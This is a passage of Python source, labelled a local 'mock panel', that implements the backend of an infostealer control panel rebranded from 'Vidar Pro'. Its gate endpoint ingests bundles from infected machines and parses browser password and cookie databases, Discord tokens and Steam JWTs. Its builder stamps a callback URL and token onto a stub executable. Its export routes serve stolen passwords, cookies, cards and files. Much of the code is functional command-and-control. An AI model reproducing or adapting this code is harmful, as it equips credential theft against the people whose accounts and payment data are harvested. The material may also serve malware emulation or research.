        if cats:
            rows = [e for e in rows if e["action"] in cats]
        if body.get("actor"):
            rows = [e for e in rows if e["actor"] == body["actor"]]
        limit = int(body.get("limit") or 50)
        offset = int(body.get("offset") or 0)
        return {"success": True, "items": rows[offset:offset + limit], "total": len(rows),
                "limit": limit, "offset": offset}

    # -------- presets
    if "/logs/presets" in path:
        kind = body.get("type")
        if a == "create":
            item = {"id": _next_id(ST["presets"]), "type": kind, "name": body.get("name", ""),
                    "preset": body.get("preset") or {}}
            ST["presets"].append(item)
            _audit(actor, role, "preset_create", item["name"])
            return {"success": True, "preset": item}
        if a == "update":
            for p in ST["presets"]:
                if p["id"] == int(body.get("id") or 0):
                    p["name"] = body.get("name", p["name"])
                    p["preset"] = body.get("preset") or p["preset"]
                    return {"success": True, "preset": p}
            return {"success": False, "error": "not_found"}
        if a == "delete":
            pid = int(body.get("id") or 0)
            before = len(ST["presets"])
            ST["presets"] = [p for p in ST["presets"] if p["id"] != pid]
            return {"success": before != len(ST["presets"])}
        items = [p for p in ST["presets"] if not kind or p["type"] == kind]
        return {"success": True, "items": items, "presets": items}

    # -------- logs/stats (before the generic logs handlers)
    if "/logs/stats" in path and "stats-public" not in path:
        if a == "detailed_logs":
            rows = [_log_row(l) for l in _filtered(ST["logs"], body)]
            return _page(rows, body)
        if a == "toggle_share":
            ST["share"]["enabled"] = not ST["share"]["enabled"]
            if ST["share"]["enabled"] and not ST["share"]["token"]:
                ST["share"]["token"] = secrets.token_hex(12)
            return {"success": True, "shared": ST["share"]["enabled"],
                    "token": ST["share"]["token"]}
        if a == "get_share_link":
            if not ST["share"]["token"]:
                ST["share"]["token"] = secrets.token_hex(12)
            return {"success": True, "url": "/stat/%s" % ST["share"]["token"],
                    "token": ST["share"]["token"], "enabled": ST["share"]["enabled"]}
        if a == "set_start_date":
            ST["share"]["start_date"] = body.get("start_date")
            return {"success": True}
        return _stats()

    # -------- tokens (steam / discord / telegram)
    if "/logs/tokens" in path:
        parts = a.split("_")
        kind = parts[0] if parts else ""
        if kind in ST["tokens"]:
            rows = _filtered(ST["tokens"][kind], body)
            if parts[-1] == "export":
                return {"blob": _export_text(kind), "filename": _filename(kind)}
            return _page(rows, body)
        return {"success": True, "items": [], "total": 0}

    # -------- presets handled above; downloads
    if "/logs/download-tasks" in path:
        if a == "create":
            rows = _filtered(ST["logs"], body) or ST["logs"]
            item = {"id": _next_id(ST["tasks"]), "status": "done", "count": len(rows),
                    "size": sum(l["size"] for l in rows),
                    "file": "logs_%d.zip" % (len(ST["tasks"]) + 1),
                    "created_at": stamp(), "filters": {k: body[k] for k in
                                                       ("countries", "soft", "labels", "builds")
                                                       if k in body}}
            ST["tasks"].append(item)
            _audit(actor, role, "download_task_create", str(item["id"]))
            return {"success": True, "task": item}
        if a == "cancel":
            for t in ST["tasks"]:
                if t["id"] == int(body.get("id") or 0):
                    t["status"] = "cancelled"
                    return {"success": True}
            return {"success": False, "error": "not_found"}
        if a == "delete":
            tid = int(body.get("id") or 0)
            before = len(ST["tasks"])
            ST["tasks"] = [t for t in ST["tasks"] if t["id"] != tid]
            return {"success": before != len(ST["tasks"])}
        if a == "get_screenshot":
            return {"success": True, "image": _shot()}
        return {"success": True, "tasks": list(reversed(ST["tasks"])), "items": list(reversed(ST["tasks"])),
                "total": len(ST["tasks"])}

    if "/logs/download" in path:
        if a == "get_token":
            action = str(body.get("download_action") or "download")
            lid = body.get("log_id")
            rows = [l for l in ST["logs"] if not lid or l["id"] == int(lid)]
            name = "%s_%s.zip" % (action, (lid if lid else "all"))
            token = secrets.token_hex(12)
            folder = os.path.join(LOGDIR, str(int(lid))) if lid else None
            ST["downloads"][token] = {"file": name, "rows": len(rows),
                                      "size": sum(l["size"] for l in rows),
                                      "dir": folder if folder and os.path.isdir(folder) else None}
            return {"success": True, "url": "/api/download/%s" % token, "token": token}
        if a == "history":
            return {"success": True, "items": list(reversed(ST["tasks"])), "history": list(reversed(ST["tasks"]))}
        if a == "get_information":
            rows = [l for l in ST["logs"] if l["id"] == int(body.get("log_id") or 0)]
            if not rows:
                return {"success": False, "error": "not_found"}
            return {"success": True, "log": _log_row(rows[0]), "information": _log_row(rows[0])}
        if a == "preview":
            return {"success": True, "items": [_log_row(l) for l in ST["logs"][:5]],
                    "total": len(ST["logs"])}
        if a == "get_screenshot":
            return {"success": True, "image": _shot()}
        return {"success": True, "count": len(ST["logs"]),
                "size": sum(l["size"] for l in ST["logs"])}

    if "/logs/smart-button" in path:
        rows = _filtered(ST["logs"], body)
        if a == "count":
            target = body.get("target") or "archive"
            pool = [l for l in ST["logs"] if l.get("archived") == (target == "archive")]
            return {"success": True, "count": len(pool), "total": len(ST["logs"])}
        if a in ("archive", "unarchive"):
            for l in rows:
                l["archived"] = a == "archive"
            _audit(actor, role, "smart_" + a, str(len(rows)))
            return {"success": True, "affected": len(rows)}
        if a == "create":
            return route(path.replace("/logs/smart-button", "/logs/download-tasks"),
                         {"action": "create", **body}, cur)
        if a == "get_screenshot":
            return {"success": True, "image": _shot()}
        return {"success": True, "rows": [_log_row(l) for l in rows]}

    # -------- logs list / tables
    if "/logs/list" in path:
        if a == "filters":
            return {"success": True, "countries": [{"code": c, "name": c} for c in COUNTRIES],
                    "soft": SOFTS, "labels": [{"id": l["id"], "name": l["name"]} for l in ST["labels"]],
                    "builds": [{"id": p["id"], "name": p["profile_name"]} for p in ST["profiles"]]}
        if a == "bulk":
            ids = [int(x) for x in body.get("ids") or []]
            op = body.get("operation") or body.get("op")
            hit = [l for l in ST["logs"] if l["id"] in ids]
            for l in hit:
                if op == "delete":
                    pass
                elif op in ("favorite", "important"):
                    l[op] = True
                elif op in ("unfavorite", "unimportant"):
                    l[op.replace("un", "")] = False
            if op == "delete":
                ST["logs"] = [l for l in ST["logs"] if l["id"] not in ids]
            _audit(actor, role, "logs_bulk_" + str(op), str(len(hit)))
            return {"success": True, "affected": len(hit)}
        rows = [_log_row(l) for l in _filtered(ST["logs"], body)]
        rows.sort(key=lambda r: r["id"], reverse=body.get("sort_order", "desc") == "desc")
        return _page(rows, body, "logs")

    if any(p in path for p in ("/logs/passwords", "/logs/cookies", "/logs/cards", "/logs/files")):
        kind = path.rsplit("/", 1)[-1]
        rows = _filtered(ST[kind], body)
        if a in ("export", "export_list"):
            return {"blob": _export_text(kind), "filename": _filename(kind)}
        if a == "preview":
            return {"success": True, "preview": _export_text(kind)[:2000]}
        return _page(rows, body)

    return {"success": True}


def _totp(secret_b32, offset=0, step=30):
    pad = "=" * ((8 - len(secret_b32) % 8) % 8)
    key = base64.b32decode(secret_b32 + pad)
    counter = int(time.time() // step) + offset
    digest = hmac.new(key, struct.pack(">Q", counter), hashlib.sha1).digest()
    o = digest[-1] & 0x0F
    return "%06d" % ((struct.unpack(">I", digest[o:o + 4])[0] & 0x7FFFFFFF) % 1000000)


def _totp_verify(secret_b32, code):
    code = str(code or "").replace(" ", "").replace("-", "")
    return any(_totp(secret_b32, off) == code for off in (-1, 0, 1))


def _archive():
    """Real zip with the export tables and a manifest, like the download token serves."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for kind in ("passwords", "cookies", "cards", "files"):
            z.writestr(kind + ".txt", _export_text(kind))
        z.writestr("logs.json", json.dumps([_log_row(l) for l in ST["logs"]], ensure_ascii=False, indent=1))
        z.writestr("manifest.txt", "logs=%d passwords=%d cookies=%d cards=%d files=%d\n"
                   % (len(ST["logs"]), len(ST["passwords"]), len(ST["cookies"]),
                      len(ST["cards"]), len(ST["files"])))
    return buf.getvalue()


def _shot():
    svg = ("<svg xmlns='http://www.w3.org/2000/svg' width='320' height='180'>"
           "<rect width='320' height='180' fill='#141418'/>"
           "<text x='160' y='95' font-family='monospace' font-size='14' fill='#8ab4ff' "
           "text-anchor='middle'>screenshot unavailable (offline fixture)</text></svg>")
    return "data:image/svg+xml;base64," + base64.b64encode(svg.encode()).decode()


_seed()


# ---------------------------------------------------------------- storage
def _db():
    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row
    return conn


def _db_init():
    os.makedirs(DATA, exist_ok=True)
    os.makedirs(LOGDIR, exist_ok=True)
    os.makedirs(BUILDDIR, exist_ok=True)
    c = _db()
    c.executescript("""
CREATE TABLE IF NOT EXISTS logs(
 id INTEGER PRIMARY KEY, uuid TEXT, name_account TEXT, build_id TEXT, ip TEXT,
 country TEXT, os TEXT, hwid TEXT, date TEXT, created_at TEXT, size INTEGER,
 path TEXT, file TEXT, status TEXT, soft TEXT, important INTEGER, favorite INTEGER,
 empty INTEGER, archived INTEGER, note TEXT);
CREATE TABLE IF NOT EXISTS passwords(id INTEGER PRIMARY KEY AUTOINCREMENT, log_id INTEGER, url TEXT, login TEXT, password TEXT, country TEXT, soft TEXT);
CREATE TABLE IF NOT EXISTS cookies(id INTEGER PRIMARY KEY AUTOINCREMENT, log_id INTEGER, host TEXT, name TEXT, value TEXT, expires TEXT, country TEXT, soft TEXT);
CREATE TABLE IF NOT EXISTS files(id INTEGER PRIMARY KEY AUTOINCREMENT, log_id INTEGER, file TEXT, filename TEXT, ext TEXT, size INTEGER, path TEXT, country TEXT, date TEXT);
CREATE TABLE IF NOT EXISTS tokens(kind TEXT, log_id INTEGER, login TEXT, token TEXT, country TEXT);
CREATE TABLE IF NOT EXISTS builds(id INTEGER PRIMARY KEY AUTOINCREMENT, profile TEXT, build_id TEXT, file TEXT, token TEXT, created_at TEXT);
""")
    c.commit()
    c.close()


def _db_load():
    ST["logs"] = []
    ST["passwords"] = []
    ST["cookies"] = []
    ST["files"] = []
    c = _db()
    for row in c.execute("SELECT * FROM logs ORDER BY id"):
        row = dict(row)
        ST["notes"][row["id"]] = row.get("note") or ""
        ST["logs"].append(row)
    for kind in ("passwords", "cookies", "files"):
        for row in c.execute("SELECT * FROM %s ORDER BY id" % kind):
            ST[kind].append(dict(row))
    for row in c.execute("SELECT kind, log_id, login, token, country FROM tokens"):
        row = dict(row)
        bucket = ST["tokens"].setdefault(row["kind"], [])
        bucket.append({"id": len(bucket) + 1, "log_id": row["log_id"],
                       "login": row["login"], "token": row["token"],
                       "username": row["login"], "country": row["country"]})
    c.close()


def _parse_bundle(raw):
    out = []
    p = 0
    while p + 10 <= len(raw):
        (nlen,) = struct.unpack_from("<H", raw, p)
        p += 2
        (size,) = struct.unpack_from("<Q", raw, p)
        p += 8
        if nlen == 0 or p + nlen > len(raw):
            break
        name = raw[p:p + nlen].decode("utf-8", "replace")
        p += nlen
        if p + size > len(raw):
            break
        out.append((name, raw[p:p + size]))
        p += size
    return out


def _sqlite_rows(data, sql):
    try:
        con = sqlite3.connect(":memory:")
        con.deserialize(data)
        rows = con.execute(sql).fetchall()
        con.close()
        return rows
    except Exception:
        return []


def _safe_rel(name):
    return re.sub(r"^(\.\./)+", "", name.replace("\\", "/")).lstrip("/")


def _ingest(raw, build, token, ip):
    entries = _parse_bundle(raw)
    if not entries:
        return {"success": False, "error": "bad_bundle"}
    c = _db()
    row = c.execute("SELECT * FROM builds WHERE token=?", (token,)).fetchone()
    if not row and c.execute("SELECT COUNT(*) FROM builds").fetchone()[0] > 0:
        c.close()
        return {"success": False, "error": "bad_token"}
    build_id = (row["build_id"] if row else build) or "default"

    log_id = (c.execute("SELECT COALESCE(MAX(id),1000) FROM logs").fetchone()[0]) + 1
    folder = os.path.join(LOGDIR, str(log_id))
    os.makedirs(folder, exist_ok=True)

    recon = {}
    total = 0
    for name, data in entries:
        rel = _safe_rel(name)
        if not rel:
            continue
        dst = os.path.join(folder, rel)
        os.makedirs(os.path.dirname(dst) or folder, exist_ok=True)
        with open(dst, "wb") as f:
            f.write(data)
        total += len(data)
        if rel.lower().endswith("_recon.txt"):
            for line in data.decode("utf-8", "replace").splitlines():
                if ":" in line:
                    k, v = line.split(":", 1)
                    recon[k.strip().lower()] = v.strip()

    pw = 0
    ck = 0
    fl = 0
    names_lower = {os.path.basename(n).lower() for n, _ in entries}
    has_pw_txt = "passwords.txt" in names_lower
    has_ck_txt = "cookies.txt" in names_lower
    for name, data in entries:
        base = os.path.basename(name).lower()
        if base == "passwords.txt":
            for line in data.decode("utf-8", "replace").splitlines():
                parts = line.split("|")
                if len(parts) < 3:
                    continue
                c.execute("INSERT INTO passwords(log_id,url,login,password,country,soft) VALUES(?,?,?,?,?,?)",
                          (log_id, parts[0][:256], parts[1][:256], parts[2][:256],
                           recon.get("country", "XX"), recon.get("soft", "Chrome")))
                pw += 1
        elif base == "cookies.txt":
            for line in data.decode("utf-8", "replace").splitlines():
                parts = line.split("|")
                if len(parts) < 3:
                    continue
                c.execute("INSERT INTO cookies(log_id,host,name,value,expires,country,soft) "
                          "VALUES(?,?,?,?,?,?,?)",
                          (log_id, parts[0][:256], parts[1][:128], parts[2][:512], "",
                           recon.get("country", "XX"), recon.get("soft", "Chrome")))
                ck += 1
        elif base == "login data" and not has_pw_txt:
            for origin, login, password in _sqlite_rows(data, "SELECT origin_url, username_value, password_value FROM logins"):
                c.execute("INSERT INTO passwords(log_id,url,login,password,country,soft) VALUES(?,?,?,?,?,?)",
                          (log_id, origin or "", login or "", str(password or "")[:256],
                           recon.get("country", "XX"), recon.get("soft", "Chrome")))
                pw += 1
        elif base == "cookies" and not has_ck_txt:
            for host, cname, value, enc in _sqlite_rows(data, "SELECT host_key,name,value,encrypted_value FROM cookies"):
                c.execute("INSERT INTO cookies(log_id,host,name,value,expires,country,soft) "
                          "VALUES(?,?,?,?,?,?,?)",
                          (log_id, host or "", cname or "", str(value or "")[:512], "",
                           recon.get("country", "XX"), recon.get("soft", "Chrome")))
                ck += 1
        elif base == "discord.txt":
            for line in data.decode("utf-8", "replace").splitlines():
                tok = line.strip()
                if len(tok) < 20:
                    continue
                c.execute("INSERT INTO tokens(kind,log_id,login,token,country) VALUES(?,?,?,?,?)",
                          ("discord", log_id, "", tok[:512], recon.get("country", "XX")))
        elif base == "steam_jwt.txt":
            for line in data.decode("utf-8", "replace").splitlines():
                parts = line.split("|", 1)
                if len(parts) != 2 or len(parts[1]) < 20:
                    continue
                c.execute("INSERT INTO tokens(kind,log_id,login,token,country) VALUES(?,?,?,?,?)",
                          ("steam", log_id, parts[0][:128], parts[1][:4096], recon.get("country", "XX")))
        dst_rel = os.path.join(str(log_id), _safe_rel(name))
        fname = os.path.basename(name)
        c.execute("INSERT INTO files(log_id,file,filename,ext,size,path,country,date) "
                  "VALUES(?,?,?,?,?,?,?,?)",
                  (log_id, fname, fname, os.path.splitext(name)[1].lstrip(".").lower(),
                   len(data), dst_rel, recon.get("country", "XX"), iso()))
        fl += 1

    os_name = recon.get("windows", "unknown")
    c.execute("""INSERT INTO logs(id,uuid,name_account,build_id,ip,country,os,hwid,date,created_at,
                 size,path,file,status,soft,important,favorite,empty,archived,note)
                 VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)""",
              (log_id, UUID, "demo", build_id, ip, recon.get("country", "XX"), os_name,
               recon.get("hwid", ""), iso(), stamp(), total, "log_%d" % log_id,
               "log_%d.zip" % log_id, "processed", recon.get("soft", "Chrome"), 0, 0, 0, 0, ""))
    c.commit()
    c.close()
    with LOCK:
        _db_load()
    _audit("gate", "build", "log_ingest", "%s id=%d files=%d" % (build_id, log_id, fl))
    return {"success": True, "log_id": log_id, "passwords": pw, "cookies": ck, "files": fl}


def _make_build(profile_name, base_url):
    if not os.path.exists(STUB):
        return None
    token = secrets.token_hex(16)
    build_id = (profile_name or "default")[:20]
    cfg = struct.pack("<256s64s64s",
                      (base_url.rstrip("/") + "/api/gate").encode()[:255],
                      build_id.encode()[:63], token.encode()[:63])
    overlay = cfg + struct.pack("<I", len(cfg)) + b"VD01"
    fn = "%s_%s.exe" % (re.sub(r"[^A-Za-z0-9_.-]", "_", build_id), secrets.token_hex(4))
    os.makedirs(BUILDDIR, exist_ok=True)
    with open(os.path.join(BUILDDIR, fn), "wb") as f:
        f.write(open(STUB, "rb").read() + overlay)
    c = _db()
    c.execute("INSERT INTO builds(profile,build_id,file,token,created_at) VALUES(?,?,?,?,?)",
              (profile_name, build_id, fn, token, stamp()))
    c.commit()
    c.close()
    return fn


_db_init()
_db_load()


# every endpoint the SPA calls; anything else is treated as an unknown client
KNOWN_PATHS = {
    "/api/user", "/api/user/init", "/api/logs/list", "/api/logs/passwords",
    "/api/logs/cookies", "/api/logs/cards", "/api/logs/files", "/api/logs/stats",
    "/api/logs/presets", "/api/logs/download", "/api/logs/download-tasks",
    "/api/logs/smart-button", "/api/logs/tokens", "/api/builder", "/api/personal_proxy",
    "/api/wallet", "/api/worker", "/api/workers", "/api/security", "/api/settings",
    "/api/grabber", "/api/loader", "/api/hwid", "/api/labels", "/api/socks",
    "/api/telegram", "/api/notifications", "/api/action-logs", "/api/adv", "/api/incoming",
}


def _capture(path, body, ua):
    """Any client that is not the SPA: keep the request so the hit is inspectable."""
    folder = os.path.join(ROOT, "incoming")
    os.makedirs(folder, exist_ok=True)
    name = time.strftime("%Y%m%d-%H%M%S") + "-" + secrets.token_hex(4) + ".json"
    record = {"path": path, "at": stamp(), "user_agent": ua, "body": body}
    with open(os.path.join(folder, name), "w", encoding="utf-8") as f:
        json.dump(record, f, ensure_ascii=False, indent=1)
    print(f"[incoming] {path} -> incoming/{name}", flush=True)
    return record


# ---------------------------------------------------------------- http
class Handler(SimpleHTTPRequestHandler):
    def __init__(self, *a, **kw):
        super().__init__(*a, directory=ROOT, **kw)

    def end_headers(self):
        self.send_header("Cache-Control", "no-store")
        super().end_headers()

    # ---- plumbing
    def _json(self, obj, code=200, cookies=None):
        body = json.dumps(obj, ensure_ascii=False).encode()
        self.send_response(code)
        for c in cookies or []:
            self.send_header("Set-Cookie", c)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _blob(self, text, filename):
        raw = text.encode() if isinstance(text, str) else text
        self.send_response(200)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Disposition", 'attachment; filename="%s"' % filename)
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def _cur(self):
        raw = self.headers.get("Cookie") or ""
        cookies = dict(p.strip().split("=", 1) for p in raw.split(";") if "=" in p)
        sid = cookies.get("sessions")
        s = ST["sessions"].get(sid or "")
        if not s:
            return None
        cur = dict(s)
        cur["sid"] = sid
        return cur

    def _send(self, out):
        if isinstance(out, tuple):
            return self._json(out[0], out[1])
        if "blob" in out:
            return self._blob(out["blob"], out.get("filename", "export.txt"))
        if "_session" in out:
            return self._json(out["_session"], cookies=out.get("cookies"))
        return self._json(out)

    # ---- routes
    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(n) if n else b""
        path = self.path.split("?")[0]
        try:
            body = json.loads(raw.decode("utf-8") or "{}")
        except Exception:
            body = {}
        action = str(body.get("action") or "")

        if path == "/api/gate":
            token = self.headers.get("X-Token", "")
            build = self.headers.get("X-Build", "")
            with LOCK:
                res = _ingest(raw, build, token, self.client_address[0])
            return self._json(res)

        global _BASE_URL
        host = self.headers.get("Host") or "127.0.0.1:8098"
        _BASE_URL = "http://" + host

        if path not in KNOWN_PATHS and path.startswith("/api/"):
            with LOCK:
                _capture(path, body, self.headers.get("User-Agent", ""))
            return self._json({"success": True})

        with LOCK:
            cur = self._cur()
            if "/api/user/init" in path:
                if cur:
                    return self._json(_session(cur["role"], cur["user"]))
                return self._json({"success": True, "enabled": True, "user": None})
            preauth = ("/api/user" in path and action in ("login", "register", "get_captcha")) or \
                      (path.rstrip("/").endswith("/api/worker") and action == "worker_login")
            if cur is None and not preauth:
                return self._json({"success": False, "error": "unauthorized",
                                   "code": "SESSION_INVALID"}, 401)
            return self._send(route(path, body, cur))

    def do_GET(self):
        if self.path.startswith("/api/download/build/"):
            fn = os.path.basename(self.path.split("?")[0].rsplit("/", 1)[-1])
            p = os.path.join(BUILDDIR, fn)
            if not os.path.exists(p):
                return self._json({"success": False, "error": "not_found"}, 404)
            raw = open(p, "rb").read()
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", 'attachment; filename="%s"' % fn)
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)
            return

        if self.path.startswith("/api/download/"):
            token = self.path.rsplit("/", 1)[-1]
            item = ST["downloads"].get(token)
            if not item:
                return self._json({"success": False, "error": "not_found"}, 404)
            if item.get("dir"):
                buf = io.BytesIO()
                with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
                    for root, _dirs, files in os.walk(item["dir"]):
                        for fn in files:
                            full = os.path.join(root, fn)
                            z.write(full, os.path.relpath(full, item["dir"]))
                return self._blob(buf.getvalue(), item["file"])
            return self._blob(_archive(), item["file"])

        if self.path.startswith("/api/"):
            cur = self._cur()
            if "/user" in self.path:
                if cur:
                    return self._json(_session(cur["role"], cur["user"]))
                return self._json({"success": True, "enabled": True, "user": None})
            if cur is None:
                return self._json({"success": False, "error": "unauthorized"}, 401)
            return self._json({"success": True})

        rel = self.path.split("?")[0].lstrip("/")
        if not rel or not os.path.exists(os.path.join(ROOT, rel.replace("/", os.sep))):
            self.path = "/index.html"
        if self.path.endswith((".html", "/")):
            return self._html()
        if re.search(r"/assets/index-[^/]+\.js$", self.path):
            return self._js()
        return super().do_GET()

    def _html(self):
        rel = self.path.split("?")[0].lstrip("/") or "index.html"
        p = os.path.join(ROOT, rel.replace("/", os.sep))
        if not os.path.exists(p):
            p = os.path.join(ROOT, "index.html")
        body = open(p, encoding="utf-8", errors="replace").read()
        body = re.sub(r'(src|href)="(assets/|vendor/|config\.js|favicon)', r'\1="/\2', body)
        body = re.sub(r"<title>[^<]*</title>", "<title>" + BRAND + "</title>", body)
        body = re.sub(r'(<meta property="og:site_name" content=")[^"]*(")', r"\1" + BRAND + r"\2", body)
        inject = (
            '<style id="brand-fit">'
            "[data-design] .sidebar:not(.collapsed) .logo-text{"
            "font-size:10.5px!important;letter-spacing:0!important;white-space:normal!important;"
            "line-height:1.25!important;max-width:132px!important;display:block!important}"
            ".sidebar:not(.collapsed) .sidebar-header{padding-right:34px}"
            # the router transition can leave the login view stacked with opacity 0 and
            # pointer-events auto; drop it once it starts leaving
            '.login-page[class*="page-enter-leave"]{display:none!important}'
            "</style></head>"
        )
        if "</head>" in body:
            body = body.replace("</head>", inject, 1)
        raw = body.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def _js(self):
        rel = self.path.split("?")[0].lstrip("/").replace("/", os.sep)
        p = os.path.join(ROOT, rel)
        if not hasattr(self, "_jscache"):
            t = open(p, "rb").read().decode("utf-8", "replace")
            t = t.replace(">Vidar Pro<", ">" + BRAND + "<")
            t = t.replace('brand:"V-LAN"', 'brand:"' + BRAND + '"')
            # the bundle ships five builder strings only in ru; fill the en dictionary
            t = t.replace(
                'builder:{title:"Builder",subtitle:"Build management",',
                'builder:{title:"Builder",subtitle:"Build management",'
                'offline:"Builder unavailable",'
                'offlineDesc:"The build service is temporarily unavailable. Try again later.",'
                'retry:"Check again",updating:"Updating builds",'
                'updatingDesc:"A new version is rolling out; your builds update automatically. '
                'Refresh the page in a moment.",', 1)
            t = t.replace(
                'socks:{title:"SOCKS5 Proxies",description:"Manage SOCKS5 proxy list for restoration",',
                'socks:{title:"SOCKS5 Proxies",description:"Manage SOCKS5 proxy list for restoration",'
                'checking:"Checking",', 1)
            self._jscache = t.replace("K=[Qo,yc(6),wc(64)]", "K=[Qo,yc(1),wc(64)]").encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/javascript; charset=utf-8")
        self.send_header("Content-Length", str(len(self._jscache)))
        self.end_headers()
        self.wfile.write(self._jscache)

    def log_message(self, fmt, *a):
        if "/api/" in (fmt % a):
            return
        sys.stderr.write("%s\n" % (fmt % a))


if __name__ == "__main__":
    import socket as _sock

    probe = _sock.socket()
    probe.settimeout(0.6)
    try:
        probe.connect(("127.0.0.1", PORT))
        print(f"mock already running on {PORT} — exiting")
        raise SystemExit(0)
    except (ConnectionRefusedError, OSError):
        pass
    finally:
        try:
            probe.close()
        except Exception:
            pass

    print(f"mock panel on http://127.0.0.1:{PORT}/  (stateful, {len(ST['logs'])} logs)")
    ThreadingHTTPServer.allow_reuse_address = True
    ThreadingHTTPServer(("127.0.0.1", PORT), Handler).serve_forever()
